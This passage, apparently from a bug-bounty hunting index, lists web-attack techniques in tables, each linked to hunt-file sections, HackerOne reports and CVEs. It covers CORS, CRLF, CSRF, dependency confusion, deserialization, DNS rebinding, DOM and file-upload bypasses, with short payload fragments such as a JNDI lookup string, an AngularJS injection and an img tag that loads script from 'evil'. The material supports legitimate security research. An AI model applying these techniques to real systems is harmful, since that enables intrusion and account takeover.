| Unicode-whitespace prefix trim | Django / ASP.NET trim Unicode whitespace before __Host- check | hunt-cookie-tossing.md → Bypass Techniques | - |
| Path-length padding to force cookie order | seconds-in-Path or Path padding reorders duplicate cookie values | hunt-cookie-tossing.md → Bypass Techniques | - |
| PSL-gap shared cloud parent tossing | target on non-PSL shared parent (AWS/GCP/Azure amazonaws.com); one customer subdomain tosses into sibling customer scope | hunt-cookie-tossing.md → Common Root Causes | - |
| Logout session replay (no expiry on logout) | old session cookie replayed after logout to re-authenticate as victim | hunt-cookie-tossing.md → Disclosed Report Citations | H1 #1162443 |

---

## CORS

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Reflect-any-origin with credentials | server echoes request Origin into Access-Control-Allow-Origin alongside Allow-Credentials: true | hunt-cors.md → Crown Jewel Targets | H1 #235200, #769058, #958459, #1199527, #2332728, #470298 |
| Prefix-trust origin validation bypass | allowlist matches ^https://target\.com; https://target.com.evil.com accepted | hunt-cors.md → Bypass Techniques | H1 #1188471 |
| Substring-trust origin validation bypass | allowlist checks if origin contains target.com anywhere; //niche.co substring satisfied by niche.co.evil.net and scheme variants | hunt-cors.md → Bypass Techniques | H1 #426147 |
| Null origin trust | Access-Control-Allow-Origin: null accepted with credentials; sandboxed iframe / data: / file: document sends null | hunt-cors.md → Bypass Techniques | - |
| CORS + cache poisoning DoS | CDN/WP cache stores CORS-bearing response keyed WITHOUT Origin; one poisoned ACAO breaks every cross-origin consumer | hunt-cors.md → Crown Jewel Targets | H1 #591302 |
| Credential-dispensing endpoint CORS | /api/token/list-style endpoint returns API keys (credential-equivalent) behind reflect-any-origin | hunt-cors.md → Crown Jewel Targets | H1 #733017 |
| WordPress REST API default CORS posture | /wp-json/ reflects Origin by design with full Allow-Methods/Headers; risk materializes on authenticated state or behind cache | hunt-cors.md → Common Root Causes | H1 #958459, #2332728, #1188471 |
| Liferay JSONWS reflect-any-origin | /api/jsonws/* routes reflect arbitrary origins with credentials | hunt-cors.md → Common Root Causes | H1 #470298 |
| Vary: Origin false sense of safety | Vary: Origin present but origin still reflected arbitrarily; header only fixes caching | hunt-cors.md → Common Root Causes | H1 #235200 |
| Protocol / port laxity | allowlist ignores scheme or accepts http/ftp/file variants, or any port | hunt-cors.md → Bypass Techniques | H1 #426147 |
| postMessage missing origin check | window.addEventListener('message') processes event.data without event.origin validation | hunt-cors.md → Common Root Causes | - |
| http://-scheme origin trust + missing HSTS includeSubDomains | ACAO accepts insecure http:// subdomain origins with credentials; MITM / captive-portal on that subdomain injects credentialed fetch; Firefox/Safari send cookies, Chrome does not | hunt-cors.md → Crown Jewel Targets | OtterSec exchange research |
| Method / headers widening | GET reflects; repeat with POST/PUT/PATCH/DELETE and OPTIONS; WP default allows all methods | hunt-cors.md → Bypass Techniques | H1 #426147 |
| Origin IP / off-CDN testing | CDN normalizes or blocks Origin fuzzing; resolve origin IP and send Origin directly to origin | hunt-cors.md → Bypass Techniques | - |
| Subdomain takeover + CORS origin reuse | dangling subdomain taken over; allowlist matches by hostname so taken host is a trusted origin | hunt-cors.md → Related Skills & Chains | - |

---

## CRLF

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Header injection via reflected param | param reflected into Location/Set-Cookie/Content-Type/custom X-* response header; %0d%0a produces second header line on the wire | hunt-crlf.md → Crown Jewel Targets | H1 #446271, #2147132, #1943013, #171473 |
| Response splitting → XSS | double CRLF (%0d%0a%0d%0a) forges a response body with script; verify in real browser | hunt-crlf.md → Crown Jewel Targets | H1 #197279 |
| Response splitting + cache poisoning | split on a cacheable shared CDN URL; subsequent clean request serves forged body | hunt-crlf.md → Crown Jewel Targets | - |
| Nested Response Splitting CSP gadget | strict CSP script-src 'self' (no unsafe-inline); type/format/contentType param reflected into Content-Type on same-origin static route; nested split serves text/javascript that CSP permits | hunt-crlf.md → Crown Jewel Targets | Tang Cheuk Hei / siunam research |
| Header-overflow reserve/re-serve split | response headers exceed length threshold; server discards response and re-serves one containing injected bytes | hunt-crlf.md → Disclosed Report Citations | H1 #53843, #52042, #446271, #191380 |
| nginx $uri decoded CRLF injection | nginx return/rewrite/proxy_pass uses $uri (percent-decoded) not $request_uri; %0d%0a becomes live CRLF | hunt-crlf.md → Common Root Causes | - |
| Config-file SMTP parameter injection | CRLF into Grafana SMTP username/from_name/password config fields; inject rendering_args → --renderer-cmd-prefix → RCE via Image Renderer | hunt-crlf.md → Common Root Causes | H1 #1200647 |
| Python urllib CRLF → Redis / SSRF | CRLF in urllib URL query/path/host becomes raw request bytes; SET against internal Redis | hunt-crlf.md → Disclosed Report Citations | CVE-2016-5699, CVE-2019-9740, CVE-2019-9947, CVE-2019-18348; H1 #590020 |
| curl %0c/%0b control-byte CRLF confusion | form-feed/vertical-tab accepted as separators in cookies/headers by curl family | hunt-crlf.md → Disclosed Report Citations | H1 #2861797; CVE-2022-35252 |
| curl gopher protocol smuggling | %0d%0a in gopher selector speaks arbitrary TCP protocols to internal services (Redis/Memcached/SMTP) | hunt-crlf.md → Disclosed Report Citations | H1 #3477023 |
| curl SMTP command injection | CRLF in CURLOPT_MAIL_FROM/RCPT injects RCPT TO: attacker; password-reset email copied | hunt-crlf.md → Disclosed Report Citations | H1 #3414088 |
| curl CURLOPT_HAPROXY_CLIENT_IP PROXY injection | CRLF in HAProxy PROXY protocol IP field → IP spoof + protocol injection | hunt-crlf.md → Disclosed Report Citations | H1 #3633534, #3823932 |
| curl custom-header CRLF / request smuggling | raw origp in Curl_add_custom_headers serialized verbatim; HTTP/2 and HTTP/3 still carry injected headers | hunt-crlf.md → Disclosed Report Citations | H1 #3741744, #3484431, #3481849, #3505557 |
| X-Forwarded-For trust / log injection | leftmost XFF/X-Real-IP taken for ACL/rate-limit/logging; unvalidated forwarding headers inject into logs | hunt-crlf.md → Common Root Causes | CVE-2017-7528, CVE-2011-3624, CVE-2011-3187 |
| Bare LF / bare CR bypass | filters match %0d%0a pair only; %0a alone splits for curl, CR alone for some proxies | hunt-crlf.md → Bypass Techniques | H1 #3785919 |
| obs-fold continuation TE/CL desync | CRLF + SP continuation hides injected token from newline regexes; smuggles Transfer-Encoding: chunked into CL/TE desync | hunt-crlf.md → Bypass Techniques | - |
| Single-CRLF header gadget chain | only 1× CRLF possible: inject Referrer-Policy unsafe-url (leak OAuth tokens), Refresh redirect, cache headers, Connection Keep-Alive (SSRF), X-Correlation/LB context | hunt-crlf.md → Bypass Techniques | Oracle EBS CVE-2025-61882 class |
| Double / recursive encoding bypass | %250d%250a when WAF/LB decodes once and app decodes again | hunt-crlf.md → Bypass Techniques | - |
| Parser-precedence duplicate Location | two Location headers: Firefox uses last, Chrome/IE use first | hunt-crlf.md → Bypass Techniques | MFSA 2011-39 |
| Mozilla redirect_uri CRLF header injection | CRLF in redirect_uri injects header into auth/authorize redirect response | hunt-crlf.md → Real Impact Examples | H1 #2147132 |

---

## CSRF

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| SameSite=Lax sibling-subdomain bypass | attacker controls any sibling subdomain of shared parent; SameSite=Lax moot for same-site cross-origin | hunt-csrf.md → Disclosed Report Citations | CVE-2024-22424 (Argo CD) |
| GraphQL mutations-via-GET | X-CSRF-Token validation skipped when method=GET; GraphQL accepts mutations via ?query=mutation{...} | hunt-csrf.md → Disclosed Report Citations | H1 #1122408 (GitLab) |
| Framework-wide CSRF middleware disabled | code change turns off CSRF middleware across all endpoints | hunt-csrf.md → Disclosed Report Citations | H1 #1483327 (Stripe Dashboard) |
| Path-traversal CSRF-token bypass | router matches post-traversal path for execution but pre-traversal path for CSRF-protection scope | hunt-csrf.md → Disclosed Report Citations | H1 #1497169; CVE-2022-23732 (GitHub Enterprise) |
| Social-account link CSRF → ATO | OAuth-link callback token not user-bound; attacker-issued link callbacks accepted on victim session | hunt-csrf.md → Disclosed Report Citations | H1 #1727221 (HackerOne) |
| Reverse login CSRF | GET-able confirmation/token URL transitions unauth session into attacker's authenticated session | hunt-csrf.md → Disclosed Report Citations | H1 #547 |
| JSON CSRF via text/plain enctype | form enctype=text/plain produces valid JSON body; simple request skips CORS preflight; cookies attached | hunt-csrf.md → Payload & Detection Patterns | H1 #1483327; heartbeat/activity APIs |
| Token omission | CSRF token field removed entirely from POST; server returns 200 | hunt-csrf.md → Step-by-Step Hunting Methodology | - |
| Token staticness per session | authenticity_token / csrfmiddlewaretoken same across page loads or across sessions | hunt-csrf.md → Common Root Causes | H1 Airbnb, Mozilla variants |
| POST→GET method switch | server validates token only on POST; switch to GET and remove token | hunt-csrf.md → Bypass Techniques | H1 #1122408 |
| Referer/Origin omission | Origin omitted on form submit (Firefox/IE); null origin via sandboxed iframe; Referer stripped on HTTPS→HTTP | hunt-csrf.md → Bypass Techniques | - |
| Referer manipulation via history.pushState | server checks Referer.includes('target.com'); pushState injects target domain into Referer | hunt-csrf.md → Bypass Techniques | - |
| Referer suppression via meta no-referrer | Referer validation depends on presence not content; meta no-referrer omits header | hunt-csrf.md → Bypass Techniques | - |
| OAuth RelayState not validated | SAML/OIDC RelayState treated as redirect hint not CSRF state; inject external URLs | hunt-csrf.md → Common Root Causes | - |
| Cookie-stored CSRF token anti-pattern | CSRF token in cookie (Set-Cookie: csrf_token=); cookie revelation reveals token | hunt-csrf.md → Common Root Causes | - |
| X-CSRF-TOKEN: Undefined header acceptance | server validates header presence not value; JS undefined serializes as "Undefined" | hunt-csrf.md → Bypass Techniques | - |
| Empty Authorization header CSRF bypass | Authorization: empty header bypasses middleware checking presence not value | hunt-csrf.md → Payload & Detection Patterns | - |
| SameSite=None without Secure | Chrome rejects cookie entirely; CSRF protection broken differently | hunt-csrf.md → Common Root Causes | - |
| GA __utmz cookie injection | attacker injects CSRF token into third-party analytics cookie via Referer; comma-delimited parsing + subdomain rewrite | hunt-csrf.md → Bypass Techniques | - |
| S3 presigned upload redirect chain | completion endpoint accepts attacker-controlled bucket/key/etag from cross-origin redirect | hunt-csrf.md → Common Root Causes | - |
| Desktop URI scheme handler CSRF | nc:// / snapchat:// / myapp:// handlers bypass browser SameSite/origin; path traversal + param injection | hunt-csrf.md → Common Root Causes | - |
| Nested callback/redirect parameter smuggling | attacker controls st.rtu nested param carrying action bus; token validated but action driven by nested param | hunt-csrf.md → Bypass Techniques | - |
| _method override + Origin gap | POST→PATCH/DELETE via _method; Firefox/IE omit Origin on form submit | hunt-csrf.md → Bypass Techniques | - |
| Multi-stage CSRF chain | first CSRF (change security answer) enables second CSRF (change password) by removing step-up auth | hunt-csrf.md → Common Root Causes | - |
| CSRF+XSS chain via POST body reflection | token present but XSS delivered via CSRF (frm_email / CFID reflection in POST body) | hunt-csrf.md → Common Root Causes | ColdFusion CFID/CFTOKEN |
| Clickjacking as CSRF bypass | page framable (no XFO/frame-ancestors); invisible iframe; request same-origin so all CSRF checks pass | hunt-csrf.md → Bypass Techniques | - |
| Chained CSRF via CRLF cookie injection | CSRF token tied to non-session cookie; inject cookie via CRLF Set-Cookie on another endpoint | hunt-csrf.md → Bypass Techniques | - |
| Custom proprietary header name discovery | non-standard CSRF header (X-tumblr-form-key, X-XTKN) validated by name not value | hunt-csrf.md → Common Root Causes | - |
| Token transmitted over plaintext HTTP | CSRF token exposed via non-HTTPS channel (subscribe endpoint over HTTP) | hunt-csrf.md → Common Root Causes | - |
| Integration management GET state change | third-party integration endpoints accept GET for state-changing actions (no_auth_mode=1) | hunt-csrf.md → Common Root Causes | - |
| OAuth initiation endpoint CSRF | GET /auth/slack and similar initiation endpoints lack CSRF protection | hunt-csrf.md → Common Root Causes | - |
| Duende BFF X-CSRF: 1 not user-bound | static X-CSRF: 1 header antiforgery; same-origin script with any role reaches admin endpoints | hunt-csrf.md → Duende BFF | Duende BFF design-level |
| Duende BFF SignalR /negotiate carve-out | hub paths DisableAntiforgery(); WebSocket opens with session cookie, no X-CSRF; CSWSH to hub methods | hunt-csrf.md → Duende BFF | - |
| Duende BFF cookie Domain wildcard | Cookie.Domain=.example.com drops __Host-; subdomain takeover sets attacker session cookie | hunt-csrf.md → Duende BFF | - |
| On-Site Request Forgery via src reflection | user input reflected in img/video/audio/iframe src; GET state-changing endpoint; same-origin cookies sent | hunt-csrf.md → On-Site Request Forgery (OSRF) | - |

---

## Dependency Confusion

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Private name published on public registry | internal package name exists on private registry but not public; publish higher version; build resolves publicly | hunt-dependency-confusion.md → Crown Jewel Targets | H1 #1007014 (Uber), #1104874 (Basecamp), #1187816 (Sifchain), #1763343 (Hyperledger) |
| Registry priority / best-version-wins | npm unscoped names resolve by highest matching version; pip --extra-index-url ordering; Bundler source block order; Maven repo order; Go GOPROXY fallback | hunt-dependency-confusion.md → Bypass Techniques | H1 #1007014, #1104874 |
| Scoped-package org squatting | register @<company> on npm before company; publish @<company>/internal-lib | hunt-dependency-confusion.md → Bypass Techniques | H1 #462503 (GitLab) |
| Transitive dependency postinstall | pinned direct dep's own dependencies with postinstall run without import; event-stream → flatmap-stream | hunt-dependency-confusion.md → Bypass Techniques | H1 #450006 |
| npx binary-name takeover | npx <bin> treats unknown binary as package name; publish unscoped <bin> even when real tool is scoped | hunt-dependency-confusion.md → Payload & Detection Patterns | - |
| Unclaimed S3 bucket in install script | install script downloads artifact from unclaimed bucket; attacker hosts artifact → RCE on every installer | hunt-dependency-confusion.md → Bypass Techniques | H1 #399166 (Rocket.Chat), #1397826 (Tendermint), #329689 (Mapbox) |
| Unclaimed CloudFront / CDN asset | CloudFront origin points at unclaimed S3; CDN caches attacker content (rubygems.org) | hunt-dependency-confusion.md → Disclosed Report Citations | H1 #2262939 (IBB) |
| GitHub repo jacking | abandoned repo referenced by package metadata/docs; attacker reclaims name | hunt-dependency-confusion.md → Bypass Techniques | H1 #1430405 |
| Name normalization / encoding variants | PyPI PEP 503 -/_/. equivalence; npm case variants; percent-encoded names; Unicode homoglyphs | hunt-dependency-confusion.md → Bypass Techniques | - |
| Version-pinning bypass | public fallback when private registry unreachable; attack transitive deps; re-publish previously-deleted version string | hunt-dependency-confusion.md → Bypass Techniques | H1 #450006 |
| CI pull_request_target supply chain | pull_request_target workflow runs untrusted PR code with base-branch secrets; RCE + PAT exfil | hunt-dependency-confusion.md → Real Impact Examples | H1 #3619287, #3619288 (DuckDuckGo) |
| GitHub Actions cache poisoning | poison Actions cache keys to inject code into later build phases; Docker secret disclosure | hunt-dependency-confusion.md → Bypass Techniques | H1 #2410111 (LF Decentralized Trust) |
| Install-time script execution without import | preinstall/postinstall/setup.py/extconf.rb/Composer scripts run automatically; no sandbox or signature check | hunt-dependency-confusion.md → Common Root Causes | H1 #450006, #346516, #358359 |
| Legitimate package account compromise | no 2FA, reused passwords, leaked publish tokens → backdoor in legitimate package | hunt-dependency-confusion.md → Real Impact Examples | CVE-2024-3094 (xz-utils), CVE-2021-4229 (ua-parser-js), CVE-2026-42994 (Bitwarden), CVE-2026-34841 (axios/Bruno) |
| Dependency policy bypass via process.binding | process.binding used to evade dependency-policy enforcement | hunt-dependency-confusion.md → Disclosed Report Citations | H1 #1946470, #2120719 |
| RubyGems request hijacking / crafted gem | gem install path traversal or request hijack on rubygems.org | hunt-dependency-confusion.md → Disclosed Report Citations | H1 #103993, #218088, #243156, #274990 |
| OS command injection in aws-cdk-lib NodejsFunction | unsanitized OsCommand helper in aws-cdk-lib → supply-chain RCE | hunt-dependency-confusion.md → Disclosed Report Citations | H1 #3637898 (AWS VDP) |

---

## Deserialization

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Java ysoserial gadget chain RCE | ObjectInputStream.readObject on request data; CommonsCollections/CommonsBeanutils/Groovy/Spring gadgets; magic bytes ac ed 00 05 / rO0AB | hunt-deserialization.md → Crown Jewel Targets | CVE-2015-4852; H1 #153026 (Starbucks) |
| Exposed RMI/JMX/T3/EJB invoker servlet | /invoker/, /jmx-console/, /wls-wsat/, EJBInvokerServlet, JMXInvokerServlet on network | hunt-deserialization.md → Common Root Causes | H1 #153026; CVE-2015-4852 |
| PHP object injection via unserialize | attacker-controlled unserialize() reaches magic-method gadgets (__wakeup/__destruct) | hunt-deserialization.md → Crown Jewel Targets | H1 #210741 (Rockstar, CVSS 10.0) |
| File-op sink as unserialize trigger | file_exists/getimagesize/include on user path triggers unserialize | hunt-deserialization.md → Disclosed Report Citations | H1 #410237 (Vanilla) |
| PHAR deserialization without unserialize | any file op on phar:// triggers metadata unserialize; embeddable in valid JPEG/GIF; upload then path-traversal/LFI to phar:// | hunt-deserialization.md → Crown Jewel Targets | H1 #921288, #1063039 (Concrete CMS) |
| Python pickle RCE via __reduce__ | pickle.loads on attacker bytes; __reduce__ → os.system | hunt-deserialization.md → Crown Jewel Targets | H1 #2334460 (IBB/Airflow XCom) |
| Pickle over unauthenticated ZeroMQ | LLM infra (vLLM/SGLang/LightLLM) pickle over ZMQ/WebSocket bound to all interfaces | hunt-deserialization.md → Real Impact Examples | CVE-2025-32444 (vLLM, CVSS 10.0) |
| .NET ViewState without MAC | __VIEWSTATE present without __VIEWSTATEMAC; forge ObjectStateFormatter directly | hunt-deserialization.md → Crown Jewel Targets | H1 #423118 (DoD) |
| .NET ViewState with leaked/static machineKey | MAC on but machineKey leaked; MSViewStateGenerator forge | hunt-deserialization.md → Crown Jewel Targets | CVE-2020-0688 (Exchange) |
| Telerik ObjectStateFormatter RCE | Telerik UI .NET ViewState deserialization; TypeConfuseDelegate gadget | hunt-deserialization.md → Real Impact Examples | CVE-2019-18935 |
| Sitecore Base64ToObject BinaryFormatter | Convert.Base64ToObject via convertToRuntimeHtml pipeline; iframe {id}_inner value attr base64 gadget; route-removal patches leave sink | hunt-deserialization.md → Crown Jewel Targets | CVE-2025-53691 (watchTowr WT-2025-0019) |
| DNN cookie deserialization | serialized DNN cookie deserialized; OS command injection | hunt-deserialization.md → Real Impact Examples | H1 #876708 (DoD) |
| Apache Shiro rememberMe default key | Set-Cookie rememberMe; default AES key decrypt → forge payload | hunt-deserialization.md → Attack Surface Signals | - |
| node-serialize eval RCE | _$$ND_FUNC$$_ marker in node-serialize unserialize | hunt-deserialization.md → Crown Jewel Targets | CVE-2017-5941 |
| Ruby Marshal.load RCE | Gem::Installer/Gem::Requirement universal gadget; magic bytes 04 08 | hunt-deserialization.md → Crown Jewel Targets | - |
| JNDI / Log4Shell | ${jndi:ldap://...} in any user-controlled field → class load → RCE | hunt-deserialization.md → Crown Jewel Targets | CVE-2021-44228 |
| vm2 sandbox escape | Node vm2 sandbox escape | hunt-deserialization.md → Disclosed Report Citations | CVE-2023-29017 |
| Unsafe yaml.load object tags | Python PyYAML / Ruby psych yaml.load accepting object tags | hunt-deserialization.md → Common Root Causes | - |
| Cookie/session smuggling serialized blob | serialize attacker object into signed/plaintext session cookie the app unpickles | hunt-deserialization.md → Bypass Techniques | H1 #876708, #2334460 |
| WAF evasion for deserialization | base64+zlib/URL-encode chains, chunked TE, magic-byte splitting, content-type confusion | hunt-deserialization.md → Bypass Techniques | - |

---

## DNS Rebinding

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| SSRF allowlist / TOCTOU bypass | validate resolved IP then fetch-by-hostname (two lookups); rebind window public→private between check and use | hunt-dns-rebinding.md → Crown Jewel Targets | H1 #632101, #541169 (GitLab); CVE-2019-5464 |
| Nextcloud dns-pin middleware rebind | dns-pin middleware tricked into rebinding → SSRF | hunt-dns-rebinding.md → Disclosed Report Citations | H1 #2115212 |
| Browser / cloud metadata credential theft | victim browser rebinds to 169.254.169.254; fetch reads IAM credentials | hunt-dns-rebinding.md → Crown Jewel Targets | CVE-2021-22969 (Concrete CMS) |
| Kubelet / Kubernetes API rebind | rebind to :10250 kubelet exec or :8080 insecure API → pod deploy / node escape | hunt-dns-rebinding.md → Crown Jewel Targets | - |
| Docker daemon rebind | rebind to 127.0.0.1:2375 unauthenticated → container create → host RCE | hunt-dns-rebinding.md → Crown Jewel Targets | - |
| Node.js --inspect debugger rebinding | inspector allowlist bypass (0.0.0.0, localhost6, .local, invalid IP fallback) → WebSocket debugger → RCE | hunt-dns-rebinding.md → Crown Jewel Targets | CVE-2018-7160, CVE-2021-22884, CVE-2022-32212; H1 #1632921, #1714979, #1069487 |
| Webhook validate-once then re-resolve | webhook validates target once then re-resolves by hostname; signed callbacks delivered to internal | hunt-dns-rebinding.md → Crown Jewel Targets | H1 #1379656, #1716069 (Omise); CVE-2026-7724 (Prefect), CVE-2026-71250, CVE-2026-71272 (Memos) |
| MCP / automation server no origin validation | loopback MCP/automation HTTP server without origin validation + CORS | hunt-dns-rebinding.md → Common Root Causes | H1 #3176157 (PortSwigger MCP) |
| IPv4-only blocklist IPv6 dodge | AAAA to ::1 / fe80::/10 / ::ffff:127.0.0.1 past IPv4 blocklist; Happy Eyeballs prefers AAAA | hunt-dns-rebinding.md → Bypass Techniques | - |
| Reserved-name / invalid-IP fallback | localhost6, .local/mDNS, 0.0.0.0, invalid IP forms that make browsers fall back to DNS | hunt-dns-rebinding.md → Bypass Techniques | CVE-2021-22884, CVE-2022-32212 |
| Redirect-as-rebinding | initial URL public-and-validated → 30x → internal target; no re-validation on hop | hunt-dns-rebinding.md → Bypass Techniques | - |
| CNAME chain skips A-record inspection | filter inspects only A records; CNAME to internal name | hunt-dns-rebinding.md → Common Root Causes | - |
| AutoGPT requests-wrapper SSRF | TTL-0 1u.ms flip past SSRF filter | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2025-31490 |
| simstudioai proxy URL TOCTOU | proxy URL validated then fetched with fresh lookup | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2025-69660 |
| MindsDB site-wide SSRF via rebinding | DNS rebinding bypassed SSRF protection site-wide | hunt-dns-rebinding.md → Real Impact Examples | CVE-2024-24759 |
| Open WebUI DNS-rebinding SSRF | resolve-once reject, client re-resolves | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2026-54020 |
| Langflow SSRF TOCTOU race | TOCTOU race with rebinding | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2026-10546 |
| Jenkins WebSocket CLI Host rebinding | Host / X-Forwarded-Host origin validation gap → anonymous CLI → Groovy RCE | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2026-33002 |
| Starlink router rebinding CSRF | router CSRF via DNS rebinding | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2023-52235 |
| F5 BIG-IP config-utility anti-DNS-pinning | config-utility DNS pinning bypass | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2019-6663 |
| Mercusys no Host validation + rebinding CORS | no Host validation; rebinding widens CORS | hunt-dns-rebinding.md → Disclosed Report Citations | CVE-2026-36604 |

---

## DOM

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| postMessage no origin check | addEventListener('message') with no e.origin gate; attacker page window.open + postMessage reaches sink | hunt-dom.md → Crown Jewel Targets | H1 #398054 (Marketo), #374919 (Drift) |
| postMessage substring origin check bypass | trusted.indexOf(e.origin)===0; register domain that is a prefix of trusted origin | hunt-dom.md → Bypass Techniques | H1 #499030 |
| postMessage e.source === window.opener always true | any page that window.open's the target passes | hunt-dom.md → Bypass Techniques | H1 #374919, #900619 |
| javascript: in location.href / redirect sink | location.href/assign sourced from URL or postMessage data with no scheme allowlist | hunt-dom.md → Common Root Causes | H1 #361287 (Semmle), #646505 (Shopify), #88719 |
| DOM clobbering document.currentScript | inject img name=currentScript src=//evil; webpack/vite/rollup/astro dynamic-load path loads attacker JS | hunt-dom.md → Crown Jewel Targets | CVE-2024-43788 (Webpack), CVE-2024-45812 (Vite), CVE-2024-47068 (Rollup), CVE-2024-47885 (Astro) |
| HTMLCollection non-writable clobber → sanitizer bypass | two tags with same id make window.X HTMLCollection; named items non-writable; escapeHtml assignment fails; remove-node gadget → undefined → unprotected sink | hunt-dom.md → Step-by-Step Hunting Methodology | Under the Beamer (ASIS CTF Quals 2025, kevin_mizu) |
| DOM clobbering sanitizer control flag | clobber _sanitized variable; sanitizer short-circuits | hunt-dom.md → Real Impact Examples | H1 #308158; CVE-2017-0928 (html-janitor) |
| Mermaid / markdown renderer stored DOM XSS | unsanitized Mermaid classDiagram / stateDiagram rendering; iframe srcdoc + clobber globals → CSRF token theft | hunt-dom.md → Crown Jewel Targets | H1 #1422166, #1106238, #1390805, #341689 (GitLab); CVE-2018-19573 |
| localStorage → innerHTML | client-side storage treated as trusted; values rendered into innerHTML | hunt-dom.md → Common Root Causes | H1 #297968 (X/Twitter) |
| Clipboard paste → innerHTML | clipboardData.getData('text/html') or contenteditable data-* into innerHTML | hunt-dom.md → Common Root Causes | H1 #1196958 (GitLab); CVE-2023-23913 (rails-ujs) |
| jQuery JSONP / $() selector sink | $.get JSONP sink or $(selectorFromURL) with attacker input | hunt-dom.md → Common Root Causes | H1 #88719 |
| Service worker token theft | register SW on scope sharing session/auth cookies; intercept /auth; harvest cookie | hunt-dom.md → Real Impact Examples | H1 #1439552 (GitLab); CVE-2022-1148 |
| Prototype pollution weakens sanitizer | pollute Object.prototype.__depth or USE_PROFILES before DOMPurify | hunt-dom.md → Bypass Techniques | CVE-2024-45801; GHSA-cj63-jhhr-wcxv |
| mXSS nesting / namespace confusion | sanitizer sees safe tree that re-parses into dangerous; svg/math/form nesting | hunt-dom.md → Bypass Techniques | CVE-2024-45801 |
| Unicode surrogate-pair WAF bypass | jQuery escapeSelector iterating charCodeAt mishandles surrogate pairs | hunt-dom.md → Bypass Techniques | H1 #2921905 (Doppler) |
| AngularJS legacy CSTI | ng-app/ng-csp on attacker wrapper; {{constructor.constructor('alert(1)')()}} | hunt-dom.md → Bypass Techniques | - |
| React dangerouslySetInnerHTML / dangerouslySetProp | unescaped attacker data into __html or SVG href taking javascript: | hunt-dom.md → Common Root Causes | - |
| Careers / landing page jQuery.append DOM XSS | query param concatenated into URL then jQuery.append'd as HTML | hunt-dom.md → Disclosed Report Citations | H1 #474656 |
| Adobe www.adobe.com DOM XSS | DOM XSS on www.adobe.com | hunt-dom.md → Disclosed Report Citations | H1 #1260825 |

---

## Exceptional Conditions

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Verbose SQL error internal disclosure | malformed input / quote forces DB exception; 5xx body echoes full SQL + PHP/db version to non-admin | hunt-exceptional-conditions.md → Crown Jewel Targets | H1 #3403450 (Revive); CVE-2025-52671 |
| Laravel APP_DEBUG=true Ignition RCE | APP_DEBUG=true in production; /_ignition/execute-solution unauthenticated; log poisoning + PHAR deserialization | hunt-exceptional-conditions.md → Real Impact Examples | H1 #2765259 (MTN); CVE-2021-3129 |
| Rocket.Chat loginToken type-confusion fail-open | "loginToken": {"$exists": false} makes token comparison return true; login as any user including admin | hunt-exceptional-conditions.md → Real Impact Examples | H1 #1447619 (Zer0) |
| Nextcloud 2FA provider-load fail-open | two-factor provider fails to load; login proceeds without 2FA | hunt-exceptional-conditions.md → Real Impact Examples | H1 #317711; CVE-2018-16465 |
| Caddy mTLS fail-open | trusted_ca_cert_file errors swallowed in ClientAuthentication.provision(); system-root CA certs accepted | hunt-exceptional-conditions.md → Real Impact Examples | CVE-2026-27586 (CVSS 9.1) |
| Django DEBUG=True traceback disclosure | DEBUG=True shipped; malformed requests return full Django tracebacks with source/paths/config | hunt-exceptional-conditions.md → Common Root Causes | CVE-2023-5457, CVE-2026-2250 |
| Sinatra show_exceptions env leak | show_exceptions on production; error page exposes env vars, source snippets, internal config | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #315205 (Greenhouse) |
| Node.js stack absolute path leak | exception stack includes full node_modules path | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #225537 (Mapbox) |
| Shipped /debug page log exposure | /debug route deployed alongside prod; real-time client error logs with session/team IDs | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #503283 (Slack) |
| Exposed debug.log path disclosure | debug.log served on public URL | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #2778441 (Nextcloud) |
| Missing custom error page verbose default | framework verbose error page on bogus route | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #228873 (PortSwigger); CVE-2023-27998 (FortiPresence) |
| DigitalSellz unauthenticated SQL echo | single quote in search surfaces full stored SQL query unauthenticated | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #20279 |
| ExpressionEngine server path + code leak | editing admin profile discloses full server path + backend code fragments | hunt-exceptional-conditions.md → Disclosed Report Citations | H1 #149212 |
| Laravel debug-mode reflected XSS | dangerous request parameter on error page reflected | hunt-exceptional-conditions.md → Disclosed Report Citations | CVE-2024-13918 |
| Livewire misconfigured sandbox RCE | unauthenticated RCE when sandbox misconfigured; malformed hydration | hunt-exceptional-conditions.md → Disclosed Report Citations | CVE-2025-54068 |
| django-debug-toolbar exposed SQLi | djdt store_id when debug toolbar exposed | hunt-exceptional-conditions.md → Disclosed Report Citations | CVE-2021-30459 |
| Debug toggle injection | APP_DEBUG/DEBUG read from request data; set in query/body/env headers | hunt-exceptional-conditions.md → Bypass Techniques | - |
| Wrong Content-Type type-path confusion | JSON to form handler or form-encoded to JSON API trips type parsing | hunt-exceptional-conditions.md → Bypass Techniques | - |

---

## File Upload

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Webshell trailing-space / double-extension bypass | .asp/.aspx with trailing space passed validation; executed on host | hunt-file-upload.md → Real Impact Examples | H1 #506646 (Starbucks, Critical 10.0) |
| Upload profile photo to any folder/extension | profile photo path/extension fully attacker-controlled | hunt-file-upload.md → Disclosed Report Citations | H1 #753375 (Stripo, Critical 9.9) |
| Unvalidated file upload RCE | no extension/content validation; webshell uploaded and executed | hunt-file-upload.md → Disclosed Report Citations | H1 #1164452 (MTN) |
